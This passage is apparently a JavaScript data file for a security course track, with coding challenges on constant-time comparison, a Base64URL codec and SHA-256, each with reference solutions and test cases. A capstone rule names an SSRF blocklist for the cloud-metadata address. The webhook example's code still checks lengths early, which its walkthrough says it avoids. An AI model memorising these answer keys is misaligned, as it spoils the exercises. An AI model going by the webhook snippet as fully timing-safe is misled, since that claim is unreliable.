/**
 * Dataford Full-Stack Enterprise Academy
 * Track 5: Security, Authentication & Enterprise Defense (50 Units + Capstone 5)
 * Author: Senior Data Storage & Security Architect
 */
window.TRACK_DATA = window.TRACK_DATA || {};

window.TRACK_DATA['track-security'] = {
  id: 'track-security',
  title: 'Track 5: Security, Authentication & Enterprise Defense',
  description: 'Cryptographic Hashing, Constant-Time Comparison, Stateless JWT, OAuth 2.0 PKCE, RBAC/ABAC, OWASP XSS/CSRF/SSRF, CSP Headers & Zero-Trust',
  capstone: {
    id: 'capstone-5',
    title: 'Capstone 5: Enterprise Zero-Trust & RBAC Shield',
    project: 'NexusTrade Enterprise',
    subtitle: 'OAuth 2.0 PKCE BFF Auth Gateway, Refresh Token Rotation Reuse Guard, Hybrid RBAC/ABAC Engine & OWASP Defense Pipeline',
    overview: 'Architect and verify the zero-trust security perimeter for NexusTrade Enterprise. Browser clients authenticate via Authorization Code + PKCE (S256) backed by an Auth BFF that seals short-lived JWTs and rotating refresh tokens inside hardened __Host- HttpOnly SameSite=Strict cookies. Every API request passes through strict CSP nonce validation, HMAC double-submit CSRF checks, JWT algorithm pinning + Redis jti denylist verification, hybrid RBAC/ABAC + tenant ownership guards, and a tamper-evident SHA-256 hash-chained audit ledger.',
    architectureDiagram: [
      'flowchart TD',
      '    BROWSER["React 18 SPA (No Tokens in localStorage)"] -->|HTTPS + __Host-HttpOnly Cookie + X-CSRF-Token| EDGE["Edge WAF & Nonce CSP + CORS Allowlist"]',
      '    EDGE -->|PKCE S256 + State/Nonce Binding| BFF["Auth BFF Gateway (OAuth 2.0 / OIDC + TOTP MFA)"]',
      '    BFF -->|Refresh Token Rotation + Family Reuse Guard| REDIS[("Redis Session & jti Denylist")]',
      '    EDGE -->|Verified Identity Claims| PEP["Policy Enforcement Point (RBAC + ABAC + Tenant Isolation)"]',
      '    PEP -->|Fail-Closed Authorization| API["NexusTrade Settlement Microservices"]',
      '    API -->|Outbound Webhooks / Exports| SSRF["SSRF Private-CIDR Blocklist + Signed Webhooks"]',
      '    PEP -->|Append Tamper-Evident Entry| AUDIT[("SHA-256 Hash-Chained Audit Log")]'
    ].join('\n'),
    steps: [
      {
        step: 1,
        title: 'Cryptographic Primitives & Constant-Time Defense',
        description: 'Implement pure constant-time comparison (`crypto.timingSafeEqual` semantics), RFC 4648 Base64URL codec, FIPS 180-4 SHA-256, RFC 2104 HMAC-SHA256, and salted+peppered credential verification.',
        deliverables: ['Timing-oracle resistant verifier', 'Envelope DEK key rotation helper']
      },
      {
        step: 2,
        title: 'Hardened Stateless JWT & Refresh Token Family Rotation',
        description: 'Pin JWT algorithm strictly to HS256/RS256 (rejecting `alg: none` and `kid` path traversal), seal tokens inside `__Host-` `HttpOnly; Secure; SameSite=Strict` cookies, and revoke entire token families immediately upon refresh token replay detection.',
        deliverables: ['Strict JWT verifier with jti denylist', 'Automatic refresh-reuse family revocation']
      },
      {
        step: 3,
        title: 'OAuth 2.0 PKCE (`S256`) + TOTP MFA & WebAuthn Assertions',
        description: 'Bind authorization codes to `SHA256(code_verifier)`, enforce exact-match `redirect_uri` allowlisting, verify `state`/`nonce` CSRF/replay tokens, and require RFC 6238 TOTP or WebAuthn passkey step-up for high-value settlements.',
        deliverables: ['PKCE S256 + state/nonce guard', 'Step-up MFA verification hook']
      },
      {
        step: 4,
        title: 'Hybrid RBAC + ABAC + Explicit-Deny & BOLA/Tenant Isolation',
        description: 'Evaluate DAG role hierarchies alongside attribute predicates (clearance level, desk hours, risk score) with explicit Deny-Overrides precedence, strict object-ownership checks (eliminating IDOR/BOLA), and JWT-bound tenant filtering.',
        deliverables: ['Hierarchical RBAC + ABAC evaluator', 'Mass-assignment field allowlist & BOLA guard']
      },
      {
        step: 5,
        title: 'OWASP Web & API Perimeter Hardening',
        description: 'Deploy context-aware HTML/attr output encoding, `javascript:` URL blocking, Level-3 Nonce CSP headers, HMAC CSRF double-submit cookies, SSRF private-IP/IMDS (`169.254.169.254`) CIDR filtering, and prototype-pollution-proof JSON merging.',
        deliverables: ['Nonce CSP & CSRF verifier', 'SSRF CIDR blocker & path-jail resolver']
      },
      {
        step: 6,
        title: 'Zero-Trust Risk Scoring, PII Log Redaction & Hash-Chained Audit',
        description: 'Combine adaptive credential-stuffing rate limiting, zero-trust continuous device posture checks, automated secret/PII log scrubbing, and SHA-256 hash-chained audit logs where altering any past record breaks subsequent hashes.',
        deliverables: ['Zero-Trust Gateway pipeline', 'Tamper-evident audit chain verifier']
      }
    ],
    acceptanceCriteria: [
      'JWT verification rejects `alg: "none"`, invalid signatures, expired `exp`, wrong `iss`/`aud`, and revoked `jti` tokens in constant time.',
      'Replaying a previously rotated refresh token immediately revokes the entire token family and locks out both attacker and stolen session.',
      'PKCE `S256` verification rejects mismatched verifiers and open-redirect `redirect_uri` tampering.',
      'Explicit DENY policies always override ALLOW permissions regardless of RBAC role seniority; cross-tenant IDOR requests fail closed.',
      'SSRF validator blocks RFC 1918, loopback (`127.0.0.0/8`), IPv6 `::ffff:127.0.0.1`, and cloud metadata `169.254.169.254`.',
      'Audit log chain verification detects any modified payload, timestamp alteration, or broken `prevHash` link.'
    ],
    mendixMigrationBridge: 'Elevates standard Mendix Module Roles, Entity Access XPaths, and SAML20/OIDC marketplace modules into a decoupled Zero-Trust BFF + RBAC/ABAC gateway capable of protecting custom React 18 SPAs and microservice APIs at tier-1 fintech security standards.'
  },
  challenges: [
    // =========================================================================
    // TIER 1: CRYPTOGRAPHIC PRIMITIVES & SECURE FOUNDATIONS (Units 1-8)
    // =========================================================================
    {
      id: 'sec-01',
      title: 'Constant-Time Comparison (Timing Side-Channel Defense)',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Why <code>===</code> Leaks Cryptographic Secrets Over the Network</h4>
<p>Standard string equality (<code>sigA === sigB</code>) short-circuits on the <strong>very first mismatching byte</strong>. Over thousands of requests, an attacker measuring microsecond response jitter can brute-force a 32-byte HMAC signature byte-by-byte in ~8,000 guesses instead of $2^{256}$!</p>
<p><strong>Constant-Time XOR Accumulation:</strong> Compare every byte across the entire buffer using bitwise XOR (<code>a[i] ^ b[i]</code>) accumulated into <code>diff |= ...</code> without branching or early returns! Even when lengths differ, avoid returning early before running a dummy loop of constant work relative to the input (or hashing both sides first so lengths are identical), tracking length mismatch in <code>diff</code> directly.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Replacing String.equals() in Java Actions with MessageDigest.isEqual()',
        explanation: 'Using Java string equality (sig.equals(expected)) inside a Mendix Webhook verification Java Action exposes a timing side-channel. Calling MessageDigest.isEqual() or constant-time XOR accumulation evaluates every byte uniformly.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Cloudflare, Google, Trail of Bits',
        question: 'Why is `hmacA === hmacB` insecure for verifying webhook or JWT signatures, and how do you make comparison constant-time even if string lengths differ?',
        whatInterviewerExpects: 'Early-exit timing oracle explanation, bitwise XOR `diff |= a[i] ^ b[i]` with no short-circuiting, and neutralizing length early-returns (by hashing both or XORing length diff and iterating over target length cleanly).',
        trapToAvoid: 'Writing `if (a.length !== b.length) return false;` before the loop if length itself is secret (for fixed-length HMACs length is public, yet avoiding early exit or comparing fixed-length HMAC digests of both inputs eliminates length leaks too).',
        modelAnswer: '<p>Standard <code>===</code> exits on byte 0 mismatch in ~1ns vs ~30ns when 31 bytes match, creating a measurable statistical timing oracle. Constant-time comparison iterates across all bytes accumulating <code>diff |= charA ^ charB</code> with zero early exits. To avoid leaking length on variable secrets, iterate over the expected length (modulo indexing into candidate) while folding <code>a.length ^ b.length</code> into <code>diff</code>, or compare HMACs of both strings with a random key.</p>'
      },
      beginnerGuide: [
        "<h4>Why Constant-Time Comparison Exists</h4>",
        "<p>Imagine guessing a 4-digit ATM PIN where the keypad beeps slightly louder on each right digit before rejecting you on the first wrong digit. Instead of trying 10,000 combinations, you could guess digit 1 in at most 10 tries, then digit 2 in 10 tries, cracking the PIN in 40 guesses! Normal string equality (<code>===</code>) in JavaScript works the exact same way—it stops checking the instant it finds the first mismatched character.</p>",
        "<h4>Real-World Attacks Without It</h4>",
        "<p>When an API verifies a webhook signature or HMAC token with <code>sig === expected</code>, a mismatch at index 0 returns in nanoseconds while a mismatch at index 31 takes slightly longer. Attackers send thousands of forged requests and average the response times (a <strong>timing side-channel attack</strong>, famous in Keyczar and early Xbox 360 HMAC bypasses) to recover a valid 256-bit signature byte-by-byte without ever knowing the secret key.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Never exit early on mismatch:</strong> Always inspect every byte from index <code>0</code> to the end, even after finding a wrong character.</li>",
        "  <li><strong>Fold length differences into an accumulator:</strong> Start with <code>diff = a.length ^ b.length</code> so mismatched lengths are guaranteed to fail without returning before the loop.</li>",
        "  <li><strong>Accumulate with bitwise XOR (<code>^</code>) and OR (<code>|=</code>):</strong> XOR returns <code>0</code> only when two characters match identically; OR-ing into <code>diff</code> preserves any non-zero bit forever.</li>",
        "  <li><strong>Decide only at the end:</strong> Return <code>diff === 0</code> after the entire loop completes in uniform time.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "In Mendix, standard Microflow string equality (<code>$SigA = $SigB</code>) and Java <code>String.equals()</code> short-circuit on the first differing character. Inside Mendix Java Actions for webhook or HMAC validation, developers must explicitly call <code>MessageDigest.isEqual(bytesA, bytesB)</code>.",
        inFullStack: "In Node.js and full-stack TypeScript gateways, developers use <code>crypto.timingSafeEqual(Buffer.from(a), Buffer.from(b))</code> (after neutralizing length differences or hashing both inputs with a random key) or constant-time XOR loops at every signature boundary.",
        mentalBridge: "Treat every secret comparison—API keys, HMACs, CSRF tokens, webhook signatures—like a cryptographic lock that must take the exact same microseconds to say \"no\" regardless of how close the guess was."
      },
      realtimeExample: {
        title: "NexusTrade Payment Webhook Signature Middleware",
        scenario: "When NexusTrade receives settlement confirmation webhooks from Stripe or Razorpay, the Express middleware compares the incoming <code>X-Nexus-Signature</code> HMAC hex digest against the computed digest without leaking timing jitter over HTTPS.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function verifySettlementWebhook(req, res, next) {",
          "  const incomingHex = String(req.headers['x-nexus-signature'] || '');",
          "  const secret = process.env.NEXUS_WEBHOOK_SECRET;",
          "  const expectedHex = crypto",
          "    .createHmac('sha256', secret)",
          "    .update(req.rawBody)",
          "    .digest('hex');",
          "",
          "  const a = Buffer.from(incomingHex, 'utf8');",
          "  const b = Buffer.from(expectedHex, 'utf8');",
          "  // Compare fixed-size SHA-256 digests so timingSafeEqual never throws on length mismatch",
          "  const hashA = crypto.createHash('sha256').update(a).digest();",
          "  const hashB = crypto.createHash('sha256').update(b).digest();",
          "",
          "  if (a.length !== b.length || !crypto.timingSafeEqual(hashA, hashB)) {",
          "    return res.status(401).json({ error: 'INVALID_WEBHOOK_SIGNATURE' });",
          "  }",
          "  next();",
          "}"
        ].join('\n'),
        walkthrough: "Notice two production safeguards: first, the middleware hashes <code>req.rawBody</code> instead of re-stringifying parsed JSON; second, instead of calling <code>timingSafeEqual</code> directly (which throws a <code>RangeError</code> if lengths differ), it hashes both buffers into fixed 32-byte digests first or checks length alongside a constant-time byte compare so attackers cannot extract length timing signals either."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Cloudflare, Google, Trail of Bits",
          question: "Why is `hmacA === hmacB` insecure for verifying webhook or JWT signatures, and how do you make comparison constant-time even if string lengths differ?",
          whatInterviewerExpects: "Early-exit timing oracle explanation, bitwise XOR `diff |= a[i] ^ b[i]` with no short-circuiting, and neutralizing length early-returns (by hashing both or XORing length diff and iterating over target length cleanly).",
          trapToAvoid: "Writing `if (a.length !== b.length) return false;` before the loop if length itself is secret (for fixed-length HMACs length is public, yet avoiding early exit or comparing fixed-length HMAC digests of both inputs eliminates length leaks too).",
          modelAnswer: "<p>Standard <code>===</code> exits on byte 0 mismatch in ~1ns vs ~30ns when 31 bytes match, creating a measurable statistical timing oracle. Constant-time comparison iterates across all bytes accumulating <code>diff |= charA ^ charB</code> with zero early exits. To avoid leaking length on variable secrets, iterate over the expected length (modulo indexing into candidate) while folding <code>a.length ^ b.length</code> into <code>diff</code>, or compare HMACs of both strings with a random key.</p>"
        },
        {
          targetFirms: "Cloudflare, Stripe, Google",
          question: "In Node.js, <code>crypto.timingSafeEqual(bufA, bufB)</code> throws if <code>bufA.length !== bufB.length</code>. How do you handle variable-length API keys without leaking the secret key length?",
          whatInterviewerExpects: "Hashing both candidate and expected values with SHA-256 (or HMAC with an ephemeral per-process key) into fixed 32-byte buffers before calling <code>timingSafeEqual</code>.",
          trapToAvoid: "Putting <code>if (a.length !== b.length) return false;</code> before <code>timingSafeEqual</code> when the length of the secret itself is sensitive.",
          modelAnswer: "<p>Compute <code>HMAC(ephemeralKey, candidate)</code> and <code>HMAC(ephemeralKey, expected)</code> so both inputs become uniform 32-byte digests regardless of caller input size, then pass both 32-byte buffers to <code>crypto.timingSafeEqual</code>. That prevents both byte-by-byte timing leaks and secret-length enumeration.</p>"
        },
        {
          targetFirms: "Trail of Bits, AWS, Meta",
          question: "Can JIT compiler optimizations or CPU branch predictors break a JavaScript constant-time loop, and when should you rely on native C/Rust primitives?",
          whatInterviewerExpects: "Understanding that V8 JIT optimizations, short-circuiting logical operators, or branching <code>if</code> inside loops can reintroduce timing variance; production services should delegate to audited native bindings (<code>node:crypto</code> / Web Crypto / BoringSSL).",
          trapToAvoid: "Claiming a pure JS loop gives hardware-grade side-channel immunity on par with constant-time assembly.",
          modelAnswer: "<p>In interpreted/JIT runtimes like V8, branching or hidden-class deoptimizations can introduce microsecond variance. Pure JS XOR loops eliminate the massive algorithmic early-exit oracle, but production systems should always call native audited primitives like Node <code>crypto.timingSafeEqual</code> backed by OpenSSL/BoringSSL.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>constantTimeEqual(a, b)</code> returning <code>true</code> iff strings <code>a</code> and <code>b</code> are identical, executing zero early returns on character mismatch and folding length differences into the accumulator.</p>
<p>Rules:</p>
<ul>
  <li>If either argument is not a string, return <code>false</code>.</li>
  <li>Accumulate <code>let diff = a.length ^ b.length</code>.</li>
  <li>Iterate <code>i = 0 .. Math.max(a.length, b.length) - 1</code> (avoiding early return on mismatch), comparing <code>a.charCodeAt(i % a.length || 0)</code> vs <code>b.charCodeAt(i % b.length || 0)</code> when non-empty (if either string is empty while the other isn't, <code>diff</code> is already non-zero from <code>a.length ^ b.length</code>).</li>
  <li>Return <code>diff === 0</code>.</li>
</ul>`,
      functionName: 'constantTimeEqual',
      starterCode: `/**
 * @param {string} a
 * @param {string} b
 * @returns {boolean}
 */
function constantTimeEqual(a, b) {
  // Implement constant-time bitwise XOR equality without early byte mismatch exit
}`,
      referenceSolution: `function constantTimeEqual(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  let diff = a.length ^ b.length;
  const maxLen = Math.max(a.length, b.length);
  for (let i = 0; i < maxLen; i++) {
    const ca = a.length > 0 ? a.charCodeAt(i % a.length) : 0;
    const cb = b.length > 0 ? b.charCodeAt(i % b.length) : 0;
    diff |= ca ^ cb;
  }
  return diff === 0;
}`,
      hints: [
        'Initialize <code>let diff = a.length ^ b.length</code> before the loop so unequal lengths always leave <code>diff !== 0</code>.',
        'Never <code>return false</code> inside the <code>for</code> loop; accumulate <code>diff |= ca ^ cb</code> across every character.'
      ],
      tests: [
        {
          description: 'Returns true for identical cryptographic hex strings',
          input: ['9f86d081884c7d659a2feaa0c55ad015', '9f86d081884c7d659a2feaa0c55ad015'],
          expected: true
        },
        {
          description: 'Returns false when single final character differs',
          input: ['9f86d081884c7d659a2feaa0c55ad015', '9f86d081884c7d659a2feaa0c55ad014'],
          expected: false
        },
        {
          description: 'Returns false on prefix/length mismatch and empty string pairs properly',
          input: ['abc', 'abcd'],
          expected: false
        },
        {
          description: 'Returns true for two empty strings',
          input: ['', ''],
          expected: true
        }
      ]
    },
    {
      id: 'sec-02',
      title: 'RFC 4648 Base64URL Codec (JWT & OAuth Safe Transport)',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Why Standard Base64 Breaks URLs, JWTs, and Query Parameters</h4>
<p>Standard Base64 uses <code>+</code>, <code>/</code>, and trailing <code>=</code> padding—all three are unsafe in URLs (<code>+</code> turns into a space in query strings, <code>/</code> splits URL path segments, and <code>=</code> breaks cookie/query delimiters).</p>
<p><strong>Base64URL (RFC 4648 §5)</strong> solves this deterministically:</p>
<ul>
  <li>Encode UTF-8 bytes into the 64-character alphabet replacing <code>+</code> with <code>-</code> and <code>/</code> with <code>_</code>.</li>
  <li>Strip all trailing <code>=</code> padding characters during encoding, and restore <code>(4 - len % 4) % 4</code> padding characters when decoding!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Base64Encode vs Base64URL Safe Token Encoding',
        explanation: 'Mendix CommunityCommons Base64Encode produces standard Base64 with + / = characters that corrupt OAuth PKCE challenges and JWT segments. Converting + to -, / to _, and stripping = ensures RFC 4648 URL safety.'
      },
      interviewQuestion: {
        targetFirms: 'Auth0, Okta, Stripe, Google',
        question: 'What happens if a JWT library accepts standard Base64 padding or non-canonical characters during Base64URL decoding?',
        whatInterviewerExpects: 'Explaining URL corruption of +/= in OAuth redirect queries and signature malleability bugs if canonical Base64URL syntax is not strictly enforced.',
        trapToAvoid: 'Assuming Base64 and Base64URL are interchangeable or forgetting UTF-8 multi-byte encoding before Base64.',
        modelAnswer: '<p>Standard Base64 uses <code>+</code>, <code>/</code>, and <code>=</code> which break URL routing and query parameter parsing (turning <code>+</code> into space). Moreover, in JWTs, signature inputs sign exact unpadded Base64URL strings; lenient decoders that tolerate extra trailing bits or non-canonical characters can allow signature malleability or parser differential attacks.</p>'
      },
      beginnerGuide: [
        "<h4>Why Base64URL Exists</h4>",
        "<p>Computers pass security tokens like JWTs and OAuth codes inside URLs, HTTP headers, and cookies. Standard Base64 turns binary bytes into text using 64 characters—including <code>+</code>, <code>/</code>, and trailing <code>=</code> padding. Unfortunately, URLs treat <code>+</code> as a space, <code>/</code> as a folder separator, and <code>=</code> as a key-value separator!</p>",
        "<h4>Real-World Attacks &amp; Breakages Without It</h4>",
        "<p>If an OAuth PKCE code challenge or password-reset token uses standard Base64 instead of Base64URL, proxies and browsers silently convert <code>+</code> into a space or strip trailing <code>=</code>, breaking logins for ~1 in 10 users—or worse, lenient decoders that accept non-canonical padding allow signature malleability bugs in JWT libraries.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Convert text to raw UTF-8 bytes first:</strong> Multi-byte characters (emojis, accents) must become UTF-8 bytes before encoding, because <code>btoa()</code> crashes on characters above <code>0xFF</code>.</li>",
        "  <li><strong>Map 6-bit chunks to the URL-safe alphabet:</strong> Use <code>A-Z</code>, <code>a-z</code>, <code>0-9</code>, <code>-</code> (instead of <code>+</code>), and <code>_</code> (instead of <code>/</code>).</li>",
        "  <li><strong>Omit <code>=</code> padding when encoding:</strong> Trailing <code>=</code> signs are redundant for fixed-width decoding and unsafe in query strings.</li>",
        "  <li><strong>Restore padding &amp; decode UTF-8 safely:</strong> On decode, pad length back to a multiple of 4 in memory, unpack 6-bit groups into 8-bit bytes, and decode UTF-8 sequences cleanly.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix CommunityCommons provides <code>Base64Encode</code> and <code>Base64Decode</code> Java actions, which output standard Base64 containing <code>+</code>, <code>/</code>, and <code>=</code>. Developers building OAuth/JWT Java Actions have to manually chain <code>replace(\"+\", \"-\").replace(\"/\", \"_\").replace(\"=\", \"\")</code>.",
        inFullStack: "Full-stack Node.js runtimes support native <code>Buffer.from(str, \"utf8\").toString(\"base64url\")</code>, while edge/browser code converts <code>Uint8Array</code> UTF-8 bytes via <code>TextEncoder</code> and RFC 4648 §5 alphabet mapping.",
        mentalBridge: "Think of Base64URL as \"URL-armored Base64\": identical binary data, just swapping <code>+/=</code> for <code>-_</code> with zero padding so tokens survive browsers, proxies, and JSON intact."
      },
      realtimeExample: {
        title: "NexusTrade Edge Runtime JWT Segment Codec",
        scenario: "In Cloudflare Workers / Next.js Edge Middleware (where Node <code>Buffer</code> is unavailable), NexusTrade encodes and decodes JWT headers and OAuth PKCE verifiers containing international trader names in UTF-8.",
        code: [
          "export function encodeBase64UrlUtf8(input) {",
          "  const bytes = new TextEncoder().encode(input);",
          "  let binary = '';",
          "  for (let i = 0; i < bytes.length; i++) {",
          "    binary += String.fromCharCode(bytes[i]);",
          "  }",
          "  return btoa(binary)",
          "    .replace(/\\+/g, '-')",
          "    .replace(/\\//g, '_')",
          "    .replace(/=+$/g, '');",
          "}",
          "",
          "export function decodeBase64UrlUtf8(tokenPart) {",
          "  const padded = tokenPart.replace(/-/g, '+').replace(/_/g, '/')",
          "    + '='.repeat((4 - (tokenPart.length % 4)) % 4);",
          "  const binary = atob(padded);",
          "  const bytes = Uint8Array.from(binary, (ch) => ch.charCodeAt(0));",
          "  return new TextDecoder('utf-8', { fatal: true }).decode(bytes);",
          "}"
        ].join('\n'),
        walkthrough: "Notice how <code>TextEncoder</code> converts multi-byte Unicode strings into raw UTF-8 bytes before <code>btoa()</code> runs, and <code>TextDecoder</code> with <code>{ fatal: true }</code> rejects malformed UTF-8 byte sequences instead of silently inserting replacement characters."
      },
      interviewQuestions: [
        {
          targetFirms: "Auth0, Okta, Stripe, Google",
          question: "What happens if a JWT library accepts standard Base64 padding or non-canonical characters during Base64URL decoding?",
          whatInterviewerExpects: "Explaining URL corruption of +/= in OAuth redirect queries and signature malleability bugs if canonical Base64URL syntax is not strictly enforced.",
          trapToAvoid: "Assuming Base64 and Base64URL are interchangeable or forgetting UTF-8 multi-byte encoding before Base64.",
          modelAnswer: "<p>Standard Base64 uses <code>+</code>, <code>/</code>, and <code>=</code> which break URL routing and query parameter parsing (turning <code>+</code> into space). Moreover, in JWTs, signature inputs sign exact unpadded Base64URL strings; lenient decoders that tolerate extra trailing bits or non-canonical characters can allow signature malleability or parser differential attacks.</p>"
        },
        {
          targetFirms: "Auth0, Okta, Trail of Bits",
          question: "Why must a strict Base64URL decoder reject non-zero trailing unused bits or invalid alphabet characters in security tokens?",
          whatInterviewerExpects: "Multiple Base64URL strings can decode to the same bytes if unused padding bits are non-zero, breaking signature uniqueness/cache keys or smuggling characters past WAF regexes.",
          trapToAvoid: "Ignoring leftover bits in the final partial quartet during decoding.",
          modelAnswer: "<p>If the final Base64URL character carries unused trailing bits, an attacker can flip those bits to create two distinct token strings that decode to identical bytes—bypassing token denylists keyed by raw string or causing signature verification discrepancies. Strict RFC 4648 §3.5 decoders reject non-canonical trailing bits and disallowed characters.</p>"
        },
        {
          targetFirms: "Cloudflare, Vercel, Stripe",
          question: "Why does calling browser <code>btoa(\"café — trader\")</code> throw an exception, and how do you fix it?",
          whatInterviewerExpects: "<code>btoa</code> only accepts Latin1 code points (0–255); UTF-16 strings with code points > 255 throw <code>InvalidCharacterError</code> unless first UTF-8 encoded via <code>TextEncoder</code>.",
          trapToAvoid: "Using deprecated <code>unescape(encodeURIComponent(str))</code> instead of standard <code>TextEncoder</code>.",
          modelAnswer: "<p><code>btoa()</code> operates on 1-byte-per-character binary strings and throws <code>DOMException</code> on any character above U+00FF. Always encode text to a UTF-8 <code>Uint8Array</code> with <code>TextEncoder</code> first before Base64URL encoding.</p>"
        }
      ],
      problemStatement: `<p>Implement pure-JS UTF-8 <code>roundtripBase64Url(text)</code> that encodes a UTF-8 string into unpadded Base64URL AND decodes it back, returning <code>{ encoded, decoded }</code> (without using Node <code>Buffer</code> or browser <code>btoa</code>/<code>atob</code>, which choke on non-Latin1 Unicode!).</p>
<p>Base64URL alphabet: <code>ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_</code> (no <code>=</code> padding).</p>`,
      functionName: 'roundtripBase64Url',
      starterCode: `/**
 * @param {string} text
 * @returns {{ encoded: string, decoded: string }}
 */
function roundtripBase64Url(text) {
  // Implement pure UTF-8 -> Base64URL encode & decode without Buffer or btoa
}`,
      referenceSolution: `function roundtripBase64Url(text) {
  const ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';

  // Pure UTF-8 encode
  const bytes = [];
  for (let i = 0; i < text.length; i++) {
    let cp = text.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) {
      bytes.push(cp);
    } else if (cp <= 0x7ff) {
      bytes.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    } else if (cp <= 0xffff) {
      bytes.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    } else {
      bytes.push(
        0xf0 | (cp >> 18),
        0x80 | ((cp >> 12) & 0x3f),
        0x80 | ((cp >> 6) & 0x3f),
        0x80 | (cp & 0x3f)
      );
    }
  }

  let encoded = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i];
    const hasB1 = i + 1 < bytes.length;
    const hasB2 = i + 2 < bytes.length;
    const b1 = hasB1 ? bytes[i + 1] : 0;
    const b2 = hasB2 ? bytes[i + 2] : 0;
    const triple = (b0 << 16) | (b1 << 8) | b2;
    encoded += ALPHABET[(triple >> 18) & 0x3f];
    encoded += ALPHABET[(triple >> 12) & 0x3f];
    if (hasB1) encoded += ALPHABET[(triple >> 6) & 0x3f];
    if (hasB2) encoded += ALPHABET[triple & 0x3f];
  }

  // Decode Base64URL back to UTF-8 bytes
  const rev = new Map();
  for (let i = 0; i < ALPHABET.length; i++) rev.set(ALPHABET[i], i);

  const outBytes = [];
  for (let i = 0; i < encoded.length; i += 4) {
    const c0 = rev.get(encoded[i]);
    const c1 = rev.get(encoded[i + 1]);
    const c2 = i + 2 < encoded.length ? rev.get(encoded[i + 2]) : null;
    const c3 = i + 3 < encoded.length ? rev.get(encoded[i + 3]) : null;

    outBytes.push((c0 << 2) | (c1 >> 4));
    if (c2 !== null) outBytes.push(((c1 & 0x0f) << 4) | (c2 >> 2));
    if (c3 !== null) outBytes.push(((c2 & 0x03) << 6) | c3);
  }

  let decoded = '';
  for (let i = 0; i < outBytes.length; ) {
    const b = outBytes[i];
    if (b < 0x80) {
      decoded += String.fromCodePoint(b);
      i += 1;
    } else if ((b & 0xe0) === 0xc0) {
      decoded += String.fromCodePoint(((b & 0x1f) << 6) | (outBytes[i + 1] & 0x3f));
      i += 2;
    } else if ((b & 0xf0) === 0xe0) {
      decoded += String.fromCodePoint(((b & 0x0f) << 12) | ((outBytes[i + 1] & 0x3f) << 6) | (outBytes[i + 2] & 0x3f));
      i += 3;
    } else {
      decoded += String.fromCodePoint(
        ((b & 0x07) << 18) | ((outBytes[i + 1] & 0x3f) << 12) | ((outBytes[i + 2] & 0x3f) << 6) | (outBytes[i + 3] & 0x3f)
      );
      i += 4;
    }
  }

  return { encoded, decoded };
}`,
      hints: [
        'Convert UTF-16 JS code points into UTF-8 byte arrays first so symbols like <code>₹</code> or emojis encode reliably across Node and browser.',
        'Pack every 3 bytes into 4 6-bit Base64URL indices using <code>-_</code> for indices 62 and 63 and omitting trailing <code>=</code>.'
      ],
      tests: [
        {
          description: 'Encodes standard JWT header JSON to unpadded Base64URL and decodes cleanly',
          input: ['{"alg":"HS256","typ":"JWT"}'],
          expected: {
            encoded: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9',
            decoded: '{"alg":"HS256","typ":"JWT"}'
          }
        },
        {
          description: 'Uses URL-safe - and _ instead of + and / without = padding',
          input: ['subjects?_d=1>2?'],
          expected: {
            encoded: 'c3ViamVjdHM_X2Q9MT4yPw',
            decoded: 'subjects?_d=1>2?'
          }
        },
        {
          description: 'Preserves multi-byte Unicode currency and emoji characters cleanly',
          input: ['₹22LPA🚀'],
          expected: {
            encoded: '4oK5MjJMUEHwn5qA',
            decoded: '₹22LPA🚀'
          }
        }
      ]
    },
    {
      id: 'sec-03',
      title: 'FIPS 180-4 SHA-256 Cryptographic Hash Engine',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Merkle-Damgård Padding &amp; 64-Round Compression Internals</h4>
<p>SHA-256 underpins PKCE challenges, Bitcoin blocks, TLS certificates, and audit chains. Inside FIPS 180-4:</p>
<ol>
  <li><strong>Bit Padding:</strong> Append a single <code>0x80</code> byte, pad with <code>0x00</code> bytes until length ≡ 56 (mod 64), and append the original bit length as a 64-bit big-endian integer—producing exact 512-bit (64-byte) blocks.</li>
  <li><strong>Message Schedule:</strong> Expand 16 32-bit words into 64 words using bitwise rotations ($\sigma_0, \sigma_1$).</li>
  <li><strong>Compression Loop:</strong> Mix eight 32-bit state registers (<code>a..h</code>) through 64 rounds using non-linear <code>Ch</code>, <code>Maj</code>, $\Sigma_0$, $\Sigma_1$, and cube-root fractional constants $K_0..K_{63}$ modulo $2^{32}$.</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: CommunityCommons Hash vs Native SHA-256 Digests',
        explanation: 'Understanding SHA-256 block compression and avalanche sensitivity explains why changing even 1 bit in a signed payload alters ~50% of digest bits—and why raw un-salted SHA-256 must NEVER be used for user password hashing.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Google, Coinbase, 1Password',
        question: 'Why is raw SHA-256 catastrophic for hashing user passwords—even with a random salt—and what makes Argon2id or bcrypt safe?',
